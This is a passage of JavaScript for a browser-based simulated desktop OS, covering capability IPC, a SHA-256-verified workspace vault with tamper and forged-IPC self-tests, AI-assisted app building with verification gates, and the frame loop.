    const matches = allDesktopItems().filter(i => !query || i.label.toLowerCase().includes(query) || i.desc.toLowerCase().includes(query));
    list.replaceChildren(...matches.map(item => {
      const b = document.createElement('button');
      b.type = 'button'; b.className = 'spot-row';
      b.innerHTML = '<span>' + item.icon + ' <b>' + item.label + '</b></span><span class="dim">' + item.desc + '</span>';
      b.onclick = () => { toggleSpotlight(false); openApp(item.id); };
      return b;
    }));
  }

  // ---- Capability IPC, Vault & System 2 AI Operations ----------------------------------------------------------
  function grantIpcRoute(ep, src, dst) {
    if (!dk) return 0n;
    const tok = dk.call(DCMD.IPC_GRANT, ep, src, dst);
    ipcRoutes[ep] = { ep, active: tok !== 0n, src, dst, token: tok, lastVal: 0n, count: 0 };
    notify('Capability IPC linked ep' + ep + ': Slot ' + src + ' → Slot ' + dst, 'ok');
    renderMonitorWindow();
    return tok;
  }

  function revokeIpcRoute(ep) {
    if (!dk) return 0n;
    const cnt = dk.call(DCMD.IPC_REVOKE, ep, 0, 0);
    ipcRoutes[ep].active = false; ipcRoutes[ep].token = 0n;
    notify('Capability IPC revoked ep' + ep, '');
    renderMonitorWindow();
    return cnt;
  }

  function testForgedIpc(ep = 0) {
    if (!dk) return { refused: false };
    const route = ipcRoutes[ep];
    const attacker = (route.src + 2) & 3;
    const before = dk.num(DW.ipcRefused);
    const ret = dk.call(DCMD.IPC_FORGE, ep, attacker, route.token || 99n);
    const after = dk.num(DW.ipcRefused), pmm = dk.num(DW.pmmInUse);
    const refused = ret === 0n && after > before && pmm === 0;
    notify(refused ? '🛡 SECURITY PASS: Forged IPC blocked (0 memory leaked)' : 'Forge unexpected', refused ? 'ok' : 'bad');
    renderMonitorWindow();
    return { refused, ret: Number(ret), refusedCount: after, pmmInUse: pmm };
  }

  function buildVaultPayload() {
    const savedApps = [];
    for (const a of appLibrary.values()) {
      if (!a.builtin) savedApps.push({ id: a.id, label: a.label, icon: a.icon, unit: a.unit, source: a.source, abiVer: a.abiVer, certDigest: a.certDigest, wcet: a.wcet });
    }
    const brain = window.jotAiBridge && window.jotAiBridge.exportBrainVault ? window.jotAiBridge.exportBrainVault() : null;
    const opt = window.jotOpt && window.jotOpt.exportVaultState ? window.jotOpt.exportVaultState() : null;
    return {
      schema: 'jot.os.vault/1', savedAt: Date.now(), theme: currentTheme, focusedSlot, activeAiChoice,
      installedPackages: Array.from(installedPkgIds), browserBookmarks, ytHistory, ytSaved, vfs,
      slots: slots.map(s => ({ idx: s.idx, state: s.state, prio: s.prio, budgetUs: s.budgetUs, appId: s.appId })),
      ipcRoutes: ipcRoutes.map(r => ({ ep: r.ep, active: r.active, src: r.src, dst: r.dst })),
      savedApps, brain, opt,
    };
  }

  async function saveVault(quiet = false) {
    if (!dk) return { ok: false, reason: 'not ready' };
    const obj = buildVaultPayload();
    const payloadStr = JSON.stringify(obj), bytes = enc.encode(payloadStr);
    if (bytes.length > 131072) { notify('Vault exceeds 128 KiB', 'bad'); return { ok: false, reason: 'too large' }; }
    const n = dk.writeVaultPayload(bytes);
    dk.call(DCMD.VAULT_SEAL, n, 0, 0);
    const sha256 = dk.readSha256Hex();
    await storagePutVault({ payload: payloadStr, sha256 });
    lastVaultInfo = { verified: true, sha256, savedAt: obj.savedAt, apps: obj.savedApps.length, elites: (obj.brain ? obj.brain.elites.length : 0) + (obj.opt ? obj.opt.archive.length : 0) };
    if (!quiet) notify('🔒 Workspace sealed (SHA-256 ' + sha256.slice(0, 12) + '…)', 'ok');
    renderMonitorWindow();
    return { ok: true, sha256, bytes: n, apps: obj.savedApps.length, elites: lastVaultInfo.elites };
  }

  async function restoreVault(quiet = false) {
    if (!dk) return { ok: false, reason: 'not ready' };
    const rec = await storageGetVault();
    if (!rec) return { ok: false, reason: 'empty' };
    const bytes = enc.encode(rec.payload);
    if (bytes.length > 131072 || !dk.writeSha256Hex(rec.sha256)) return { ok: false, reason: 'malformed' };
    const n = dk.writeVaultPayload(bytes);
    if (dk.call(DCMD.VAULT_VERIFY, n, 0, 0) !== 1n) {
      lastVaultInfo.verified = false;
      notify('🛡 Tampered Vault REJECTED by SHA-256!', 'bad');
      renderMonitorWindow();
      return { ok: false, reason: 'tamper_rejected' };
    }
    const obj = JSON.parse(rec.payload);
    if (obj.schema !== 'jot.os.vault/1') return { ok: false, reason: 'bad_schema' };
    if (obj.theme) setTheme(obj.theme);
    if (obj.activeAiChoice && typeof obj.activeAiChoice === 'object') activeAiChoice = { provider: 'ollama', model: '', submodel: '', effort: '', ...obj.activeAiChoice };
    if (Array.isArray(obj.installedPackages)) installedPkgIds = new Set(obj.installedPackages);
    if (Array.isArray(obj.browserBookmarks) && obj.browserBookmarks.length) browserBookmarks = obj.browserBookmarks;
    if (Array.isArray(obj.ytHistory)) ytHistory = obj.ytHistory;
    if (Array.isArray(obj.ytSaved)) ytSaved = obj.ytSaved;
    if (obj.vfs && typeof obj.vfs === 'object') vfs = { ...defaultVfs(), ...obj.vfs };
    if (Array.isArray(obj.savedApps)) for (const a of obj.savedApps) registerAppInLibrary({ ...a, builtin: false });
    if (obj.brain && window.jotAiBridge && window.jotAiBridge.importBrainVault) window.jotAiBridge.importBrainVault(obj.brain);
    if (obj.opt && window.jotOpt && window.jotOpt.importVaultState) window.jotOpt.importVaultState(obj.opt);
    if (Array.isArray(obj.slots)) {
      const pos = [{ x: 24, y: 20 }, { x: 386, y: 20 }, { x: 748, y: 20 }, { x: 200, y: 80 }];
      for (const s of obj.slots) {
        if (s.idx < 0 || s.idx > 3) continue;
        slots[s.idx].prio = s.prio; slots[s.idx].budgetUs = s.budgetUs || 4000;
        if (s.appId && s.state > 0) { await launchAppInSlot(s.idx, s.appId, pos[s.idx]); if (s.state === 2) togglePauseSlot(s.idx); }
        else closeSlot(s.idx);
      }
    }
    if (Array.isArray(obj.ipcRoutes)) for (const r of obj.ipcRoutes) { if (r.active) grantIpcRoute(r.ep, r.src, r.dst); else revokeIpcRoute(r.ep); }
    if (typeof obj.focusedSlot === 'number') focusSlot(obj.focusedSlot);
    lastVaultInfo = { verified: true, sha256: rec.sha256, savedAt: obj.savedAt || Date.now(), apps: Array.isArray(obj.savedApps) ? obj.savedApps.length : 0, elites: (obj.brain && obj.brain.elites ? obj.brain.elites.length : 0) + (obj.opt && obj.opt.archive ? obj.opt.archive.length : 0) };
    if (!quiet) notify('🔒 Restored SHA-256 verified workspace', 'ok');
    renderFilesWindow(); renderMonitorWindow();
    return { ok: true, sha256: rec.sha256, restoredApps: lastVaultInfo.apps, elites: lastVaultInfo.elites };
  }

  async function tamperVaultAudit() {
    if (!dk) return { rejected: false };
    let rec = await storageGetVault();
    if (!rec) { await saveVault(true); rec = await storageGetVault(); }
    const bytes = enc.encode(rec.payload).slice();
    bytes[Math.floor(bytes.length / 2)] ^= 1;
    dk.writeSha256Hex(rec.sha256);
    const n = dk.writeVaultPayload(bytes);
    const before = dk.num(DW.vaultBad);
    const ok = dk.call(DCMD.VAULT_VERIFY, n, 0, 0);
    const after = dk.num(DW.vaultBad);
    const rejected = ok === 0n && after > before;
    notify(rejected ? '🛡 SECURITY PASS: 1-bit tampered Vault REJECTED!' : 'Tamper check failed', rejected ? 'ok' : 'bad');
    renderMonitorWindow();
    return { rejected, vaultBad: after };
  }

  async function createAppWithAi(promptText, targetSlot = -1, onStepCb = null, signal = undefined) {
    const bridge = window.jotAiBridge;
    const cfg = getActiveAiConfig();
    if (signal) cfg.signal = signal;
    if (!bridge || !cfg.model) return { ok: false, reason: 'Select an available AI in AI Hub (✦) first' };
    const dst = (targetSlot >= 0 && targetSlot <= 3) ? targetSlot : ((slots.find(s => s.state === 0) || slots[3]).idx);
    notify('✦ AI (' + formatAiLabel(cfg) + ') building verified app…', 'active');
    const evalCandidate = async src => {
      const built = await askFn('build', { source: src }, 60000);
      if (!built.verify.ok) return { ok: false, gate: 1, reason: built.verify.reason, diagnostics: built.diagnostics };
      if (!built.compile.ok || !built.wasm) return { ok: false, gate: 2, reason: built.compile.reason, diagnostics: built.diagnostics };
      const adm = await askFn('admit', { bytes: built.wasm, wcet: 0 }, 60000);
      if (!adm.cert || !adm.cert.ok) return { ok: false, gate: 3, reason: adm.cert ? adm.cert.reason : 'cert failed', diagnostics: adm.cert ? adm.cert.diagnostics : [] };
      if (!adm.abi || !adm.abi.ok || !adm.module) return { ok: false, gate: 4, reason: adm.abi ? adm.abi.reason : 'ABI failed', diagnostics: [] };
      return { ok: true, gate: 0, reason: '', diagnostics: [], module: adm.module, cert: adm.cert.json, telemetry: adm.telemetry, source: src };
    };
    const res = await bridge.runAiRepairLoop({
      config: cfg, maxRounds: 5,
      prompt: 'Target Practical App ABI v2 (256x256 + Keyboard + Audio) using lib/gfx2d.jots and lib/ui.jots. Keep the unit compact (~100-220 lines) and syntactically valid on Round 1. User request: ' + promptText,
      wcetBudget: 80000000, evaluate: evalCandidate,
      onStep: st => {
        notify('✦ AI Round ' + st.round + ': ' + st.status, st.status === 'VERIFIED' ? 'ok' : 'active');
        if (onStepCb) onStepCb(st);
      },
    });
    if (res.ok && res.source) {
      const unit = (/^@unit\s+(\S+)/m.exec(res.source) || ['', 'ai_app'])[1];
      const mounted = await loadSourceIntoSlot(dst, res.source, { id: 'ai:' + unit, label: unit, icon: '✦', unit, builtin: false }, false);
      if (mounted.ok) { await saveVault(true); notify('✦ Installed "' + unit + '"!', 'ok'); return { ok: true, slot: dst, unit, rounds: res.rounds }; }
    }
    notify('AI app rejected: ' + (res.reason || 'failed'), 'bad');
    return { ok: false, rounds: res.rounds || 0, reason: res.reason || 'failed' };
  }

  async function optimizeSlotWithAi(slotIdx, customConfig = null) {
    const slot = slots[slotIdx], bridge = window.jotAiBridge;
    const cfg = customConfig || getActiveAiConfig();
    if (!slot || !slot.source || !bridge || !cfg.model) return { ok: false, reason: 'No active AI or empty slot' };
    notify('⚡ Optimizing ' + slot.label + ' via ' + cfg.model + '…', 'active');
    const optPrompt = [
      'Optimize this live jot OS app for lower latency and WCET while preserving exact ABI v' + slot.abiVer + ' signature and behavior.',
      'Current exec: ' + slot.execUs + ' us. Keep @cap.grant(none) and req proof.zero_alloc(). Output ONLY the complete .jots unit.',
      '```jots', slot.source.trim(), '```',
    ].join('\n');
    const evalCandidate = async src => {
      const built = await askFn('build', { source: src }, 60000);
      if (!built.verify.ok) return { ok: false, gate: 1, reason: built.verify.reason, diagnostics: built.diagnostics };
      if (!built.compile.ok || !built.wasm) return { ok: false, gate: 2, reason: built.compile.reason, diagnostics: built.diagnostics };
      const adm = await askFn('admit', { bytes: built.wasm, wcet: 0 }, 60000);
      if (!adm.cert || !adm.cert.ok) return { ok: false, gate: 3, reason: adm.cert ? adm.cert.reason : 'cert failed', diagnostics: adm.cert ? adm.cert.diagnostics : [] };
      if (!adm.abi || !adm.abi.ok || !adm.module) return { ok: false, gate: 4, reason: adm.abi ? adm.abi.reason : 'ABI failed', diagnostics: [] };
      return { ok: true, gate: 0, reason: '', diagnostics: [], module: adm.module, cert: adm.cert.json, telemetry: adm.telemetry, source: src };
    };
    const res = await bridge.runAiRepairLoop({
      config: cfg, maxRounds: 5, prompt: optPrompt, wcetBudget: Math.max(20000000, slot.wcet || 80000000),
      evaluate: evalCandidate, onStep: st => notify('⚡ Optimizing R' + st.round + ': ' + st.status, st.status === 'VERIFIED' ? 'ok' : 'active'),
    });
    if (res.ok && res.source) {
      const nextUnit = (/^@unit\s+(\S+)/m.exec(res.source) || ['', slot.unit])[1];
      const mounted = await loadSourceIntoSlot(slotIdx, res.source, { id: 'opt:' + nextUnit, label: slot.label, icon: slot.icon, unit: nextUnit, builtin: false, bgAudio: slot.bgAudio }, true);
      if (mounted.ok) { dk.call(DCMD.ESC_CLEAR, slotIdx, 0, 0); await saveVault(true); notify('⚡ Upgraded ' + nextUnit + ' seamlessly', 'ok'); renderMonitorWindow(); return { ok: true, slot: slotIdx, rounds: res.rounds, wcet: mounted.wcet, certDigest: mounted.certDigest }; }
    }
    notify('Optimization rejected (app untouched)', 'bad');
    return { ok: false, slot: slotIdx, rounds: res.rounds || 0, reason: res.reason || 'failed' };
  }

  // ---- 60 Hz Multitasking Loop + Background Audio + Live Resource Telemetry ------------------------------------
  function deskFrame(now) {
    if (!deskActive || !initialized || !dk) { rafId = 0; return; }
    const dt = lastFrameMs > 0 ? (now - lastFrameMs) : 16.6;
    if (lastFrameMs > 0 && dt > 34) deskDropped++;
    lastFrameMs = now;
    deskFrames++;
    if (now - deskFpsSince >= 1000) {
      deskFps = Math.round(deskFrames * 1000 / Math.max(1, now - deskFpsSince));
      deskFrames = 0; deskFpsSince = now;
    }

    let execPacked = 0n, ipcHint = 0n;
    const audioBuffers = [];
    const audioMuted = !sys() || sys().getAudioState().muted;
    const padState = sys() ? sys().pollGamepads() : { connected: false, keysMask: 0n, stickX: 128, stickY: 128 };
    const padPill = $('os-bar-pad');
    if (padPill) padPill.hidden = !padState.connected;

    for (let i = 0; i < 4; i++) {
      const s = slots[i];
      if (s.state !== 1 || !s.fn) continue;
      if (dk.word(DW.slotBase + i * DW.slotStride + 11) > 0n) s.paramA = dk.word(DW.slotBase + i * DW.slotStride + 10) & 255n;
      const win = windows.get('wasm-' + i);
      if (win && win.minimized && !s.bgAudio) continue;
      const isFocusedWasm = win && focusedWinId === win.id && !win.minimized;
      const keys = isFocusedWasm ? (keysMask | padState.keysMask) : 0n;
      const pA = isFocusedWasm && padState.connected ? BigInt(padState.stickX) : s.paramA;
      const pB = isFocusedWasm && padState.connected ? BigInt(padState.stickY) : s.paramB;
      const t0 = performance.now();
      let ret = 0n;
      try {
        s.tick += 1n;
        if (s.abiVer >= 2) {
          const ptr = (BigInt(s.mouse.down ? 1 : 0) << 32n) | (BigInt(s.mouse.y & 1023) << 16n) | BigInt(s.mouse.x & 1023);
          ret = BigInt.asUintN(64, s.fn(s.fbPtr, s.stPtr, s.auPtr, s.tick, ptr, keys, pA, pB));
          if (!audioMuted && s.auI32 && (isFocusedWasm || s.bgAudio)) audioBuffers.push(s.auI32);
        } else {
          ret = BigInt.asUintN(64, s.fn(s.tick, BigInt(s.mouse.x & 127), BigInt(s.mouse.y & 127), BigInt(s.mouse.down ? 1 : 0), s.paramA, s.paramB, s.stPtr, s.fbPtr));
        }
      } catch { s.state = 2; }
      const us = Math.max(1, Math.min(65535, Math.round((performance.now() - t0) * 1000)));
      s.execUs = us; s.lastRet = ret;
      execPacked |= BigInt(us) << BigInt(i * 16);
      if (s.ctx && s.img && s.fbU8 && (!win || !win.minimized)) { s.img.data.set(s.fbU8); s.ctx.putImageData(s.img, 0, 0); }

      for (const r of ipcRoutes) {
        if (r.active && r.src === i) {
          ipcHint = 1n;
          const payload = (ret !== 0n ? ret : (s.tick * 7n + BigInt(s.mouse.x))) & 0xFFFFFFFFn;
          if ((s.tick % 15n) === 0n || ret !== r.lastVal) {
            if (dk.call(DCMD.IPC_SEND, r.ep, i, payload) === 1n) { r.lastVal = payload; r.count = dk.num(DW.ipcBase + r.ep * DW.ipcStride + 7); }
          }
        }
      }
    }

    if (sys()) sys().playMixedPcm(audioBuffers);
    dk.call(DCMD.TICK, execPacked, 16667n, ipcHint);

    if ((dk.num(DW.ticks) & 7) === 0) {
      resHistory.push({ frameMs: dt, totalUs: dk.num(DW.totalExecUs), fps: deskFps, pmm: dk.num(DW.pmmInUse), audioPeak: sys() ? sys().getAudioState().peak : 0 });
      if (resHistory.length > 90) resHistory.shift();
      for (let i = 0; i < 4; i++) {
        const meta = $('desk-win-meta-' + i);
        if (meta && slots[i].state > 0) meta.textContent = slots[i].execUs + ' us · 60 Hz';
      }
      renderVolumeUi();
      renderMonitorWindow();
    }
    rafId = requestAnimationFrame(deskFrame);
  }

  function feedSystem1() {
    if (!dk || !deskActive) return;
    const tel = {
      ready_pct: dk.num(DW.telemetry + 0), starve_cnt: dk.num(DW.telemetry + 1),
      same_pct: dk.num(DW.telemetry + 2), rej_pct: dk.num(DW.telemetry + 3),
      hit_pct: dk.num(DW.telemetry + 4), regime: dk.num(DW.telemetry + 5),
      total_exec_us: dk.num(DW.telemetry + 6), active_slots: dk.num(DW.telemetry + 7),
    };
    const pill = $('os-bar-sys1');
    let extra = '';
    if (window.jotOpt && window.jotOpt.feedLiveWorkload) {
      const rep = window.jotOpt.feedLiveWorkload(tel);
      if (rep && rep.speedup) extra = ' · ' + (rep.speedup / 100).toFixed(2) + 'x';
    }
    if (pill) pill.textContent = '◈ ' + (REGIME_NAMES[tel.regime] || 'Balanced') + extra;
  }

  function updateClock() {
    const el = $('os-bar-clock');
    if (!el) return;
    const d = new Date();
    el.textContent = String(d.getHours()).padStart(2, '0') + ':' + String(d.getMinutes()).padStart(2, '0');
  }

  function mapKeyBit(code) {
    switch (code) {
      case 'ArrowLeft': case 'KeyA': return 0n;
      case 'ArrowRight': case 'KeyD': return 1n;
      case 'ArrowUp': case 'KeyW': return 2n;
      case 'ArrowDown': case 'KeyS': return 3n;
      case 'Space': return 4n;
      case 'Enter': return 5n;
      case 'KeyZ': return 6n;
      case 'KeyX': return 7n;
      case 'Backspace': return 18n;
      case 'Escape': return 19n;
      default:
        if (code && code.startsWith('Digit') && code.length === 6) return BigInt(8 + (code.charCodeAt(5) - 48));
        return -1n;
    }
  }

  function wireGlobalControls() {
    window.addEventListener('keydown', ev => {
      if (!deskActive) return;
      if ((ev.ctrlKey || ev.metaKey) && ev.key.toLowerCase() === 'k') { ev.preventDefault(); toggleSpotlight(); return; }
      if (ev.key === 'Escape') { hideContextMenu(); toggleSpotlight(false); const vp = $('os-vol-pop'); if (vp) vp.hidden = true; return; }
      const tag = ev.target && ev.target.tagName;
      if (tag === 'INPUT' || tag === 'TEXTAREA' || tag === 'SELECT') return;
      const bit = mapKeyBit(ev.code);
      if (bit >= 0n) { keysMask |= (1n << bit); ev.preventDefault(); }
    });
    window.addEventListener('keyup', ev => { const bit = mapKeyBit(ev.code); if (bit >= 0n) keysMask &= ~(1n << bit); });

    document.addEventListener('click', () => {
      hideContextMenu();
      const m = $('os-menu-pop'); if (m) m.hidden = true;
      const vp = $('os-vol-pop'); if (vp) vp.hidden = true;
    });

    // Right-click on desktop wallpaper + Drag-and-Drop files from real Local PC!
    const stage = $('os-stage');
    if (stage) {
      stage.oncontextmenu = ev => {
        if (ev.target.closest('.jot-win')) return;
        ev.preventDefault();
        showContextMenu(ev.clientX, ev.clientY, desktopContextItems());
      };
      stage.ondragover = ev => { ev.preventDefault(); stage.classList.add('drop-active'); };
      stage.ondragleave = () => stage.classList.remove('drop-active');
      stage.ondrop = async ev => {
        ev.preventDefault(); stage.classList.remove('drop-active');
        const files = Array.from(ev.dataTransfer && ev.dataTransfer.files || []);
        if (!files.length) return;
        let count = 0;
        for (const f of files) {
          if (f.size > 65536) continue;
          vfsWrite(normPath(f.name, '/home/Documents'), await f.text());
          count++;
        }
        if (count) { await saveVault(true); openFilesWindow(); notify('Dropped ' + count + ' local file(s) into /home/Documents', 'ok'); }
      };
    }

    // Bottom Strip controls
    if ($('os-menu-btn')) {
      $('os-menu-btn').onclick = e => { e.stopPropagation(); const m = $('os-menu-pop'); if (m) m.hidden = !m.hidden; };
    }
    if ($('os-menu-monitor')) $('os-menu-monitor').onclick = () => openApp('monitor');
    if ($('os-menu-devices')) $('os-menu-devices').onclick = () => openApp('devices');
    if ($('os-menu-grid')) $('os-menu-grid').onclick = () => arrangeWindows('grid');
    if ($('os-menu-save')) $('os-menu-save').onclick = () => saveVault(false);
    if ($('os-menu-brain')) $('os-menu-brain').onclick = () => window.__jotSwitchTab && window.__jotSwitchTab('brain');
    if ($('os-menu-opt')) $('os-menu-opt').onclick = () => window.__jotSwitchTab && window.__jotSwitchTab('opt');
    if ($('os-menu-shutdown')) $('os-menu-shutdown').onclick = () => { const b = $('shutdown'); if (b) b.click(); };

    if ($('os-bar-spot')) $('os-bar-spot').onclick = () => toggleSpotlight(true);
    if ($('os-bar-sound')) {
      $('os-bar-sound').onclick = async e => {
        e.stopPropagation();
        const vp = $('os-vol-pop');
        if (vp) vp.hidden = !vp.hidden;
        if (sys() && sys().listAudioOutputs) await sys().listAudioOutputs();
        renderVolumeUi();
      };
    }
    if ($('os-vol-pop')) $('os-vol-pop').onclick = e => e.stopPropagation();
    if ($('vol-range')) $('vol-range').oninput = e => { if (sys()) { sys().setVolume(e.target.value); renderVolumeUi(); } };
    if ($('vol-mute-btn')) $('vol-mute-btn').onclick = () => { if (sys()) { sys().setMuted(!sys().getAudioState().muted); renderVolumeUi(); } };
    if ($('vol-sink')) {
      $('vol-sink').onchange = async e => {
        if (!sys()) return;
        const r = await sys().setAudioOutput(e.target.value);
        notify(r.ok ? '🎧 Audio output switched' : ('Audio output: ' + r.reason), r.ok ? 'ok' : '');
        renderDevicesWindow();
      };
    }
    if ($('os-bar-pad')) $('os-bar-pad').onclick = () => openApp('devices');
    if (sys() && sys().onGamepadChange) {
      sys().onGamepadChange(({ connected, id }) => {
        notify(connected ? ('🎮 Gamepad connected: ' + id.slice(0, 40)) : '🎮 Gamepad disconnected', connected ? 'ok' : '');
        renderDevicesWindow();
      });
    }

    if ($('os-bar-sys1')) $('os-bar-sys1').onclick = () => openApp('monitor');
    if ($('os-bar-dev')) $('os-bar-dev').onclick = () => openApp('devices');
    if ($('os-bar-vault')) $('os-bar-vault').onclick = () => saveVault(false);
    if ($('os-bar-ai')) $('os-bar-ai').onclick = () => openApp('ai');
    if ($('os-spot-in')) $('os-spot-in').oninput = e => renderSpotlight(e.target.value);
    if ($('os-spotlight')) $('os-spotlight').onclick = e => { if (e.target.id === 'os-spotlight') toggleSpotlight(false); };
  }

  async function initDesk(deskModule, ask) {
    if (initialized) { setActive(true); return; }
    askFn = ask;
    attachDeskKernel(await WebAssembly.instantiate(deskModule, { env: { __jot_cap_gate: () => 0n } }));
    dk.call(DCMD.BOOT);
    setTheme(currentTheme);
    wireGlobalControls();
    renderRail();
    renderVolumeUi();
    updateClock();
    if (!clockTimer) clockTimer = setInterval(updateClock, 15000);

    // Probe existing AIs & hardware interfaces in background on boot!
    refreshAiDiscovery().catch(() => {});
    refreshDevices().catch(() => {});

    const restored = await restoreVault(true);
    if (!restored.ok) {
      openNotesWindow('/home/Documents/Welcome.txt');
      const nw = windows.get('notes');
      if (nw) { nw.x = 36; nw.y = 28; nw.w = 600; nw.h = 370; nw.el.style.left = nw.x + 'px'; nw.el.style.top = nw.y + 'px'; nw.el.style.width = nw.w + 'px'; nw.el.style.height = nw.h + 'px'; }
      notify('jot OS ready — Pick any app on the left rail · Right-click anywhere for menu', 'ok');
    } else {
      notify('Welcome back — SHA-256 verified workspace restored', 'ok');
    }

    initialized = true;
    deskFpsSince = performance.now();
    renderMonitorWindow();
    setActive(true);
    if (!sys1Timer) sys1Timer = setInterval(feedSystem1, 2000);
  }

  function setActive(on) {
    deskActive = !!on;
    if (typeof document !== 'undefined') document.body.classList.toggle('os-desktop-mode', deskActive);
    if (deskActive && initialized && !rafId) {
      lastFrameMs = 0; deskFpsSince = performance.now();
      rafId = requestAnimationFrame(deskFrame);
    }
  }

  window.jotDesk = {
    init: initDesk, setActive, openApp, closeWindow, arrangeWindows, snapWindow, setTheme,
    installPackage, uninstallPackage, switchAiHubTab,
    launchAppInSlot, closeSlot, focusSlot, grantIpcRoute, revokeIpcRoute, testForgedIpc,
    saveVault, restoreVault, tamperVaultAudit, createAppWithAi, optimizeSlotWithAi, registerAppInLibrary,
    refreshAiDiscovery, refreshDevices, showContextMenu, desktopContextItems,
    setAudioEnabled: on => { if (sys()) { sys().setMuted(!on); renderVolumeUi(); } },
    setVolume: v => { if (sys()) { const r = sys().setVolume(v); renderVolumeUi(); return r; } return null; },
    vfsList, vfsRead, vfsWrite, vfsDelete, vfsMkdir, runTerminalCommand,
    getOpenWindows: () => Array.from(windows.values()).map(w => ({ id: w.id, appId: w.appId, kind: w.kind, title: w.title, minimized: w.minimized, x: w.x, y: w.y, w: w.w, h: w.h })),
    triggerSlowSlotForTest: (slotIdx = 1) => {
      if (!dk) return null;
      const hi = BigInt(6000) << BigInt(slotIdx * 16);
      for (let i = 0; i < 5; i++) dk.call(DCMD.TICK, hi, 16667n, 0n);
      renderMonitorWindow();
      return { escActive: dk.num(DW.escActive), escSlot: dk.num(DW.escSlot) };
    },
    snapshot: () => dk ? {
      digest: dk.word(DW.digest).toString(16).padStart(16, '0'),
      theme: currentTheme,
      activeSlots: dk.num(DW.activeSlots), ticks: dk.num(DW.ticks), switches: dk.num(DW.switches),
      ipcDelivered: dk.num(DW.ipcDelivered), ipcRefused: dk.num(DW.ipcRefused), pmmInUse: dk.num(DW.pmmInUse),
      escActive: dk.num(DW.escActive), escSlot: dk.num(DW.escSlot), sys2Swaps: dk.num(DW.sys2Swaps),
      vaultSeals: dk.num(DW.vaultSeals), vaultOk: dk.num(DW.vaultOk), vaultBad: dk.num(DW.vaultBad),
      vault: lastVaultInfo, dropped: deskDropped, vfsCount: Object.keys(vfs).length, openWindows: windows.size,
      audio: sys() ? sys().getAudioState() : null,
      aiDiscovered: lastAiScan.discovered.length,
      hwReady: !!lastHwProbe,
      slots: slots.map(s => ({ idx: s.idx, state: s.state, unit: s.unit, abiVer: s.abiVer, execUs: s.execUs, tick: Number(s.tick) })),
    } : null,
  };
})();
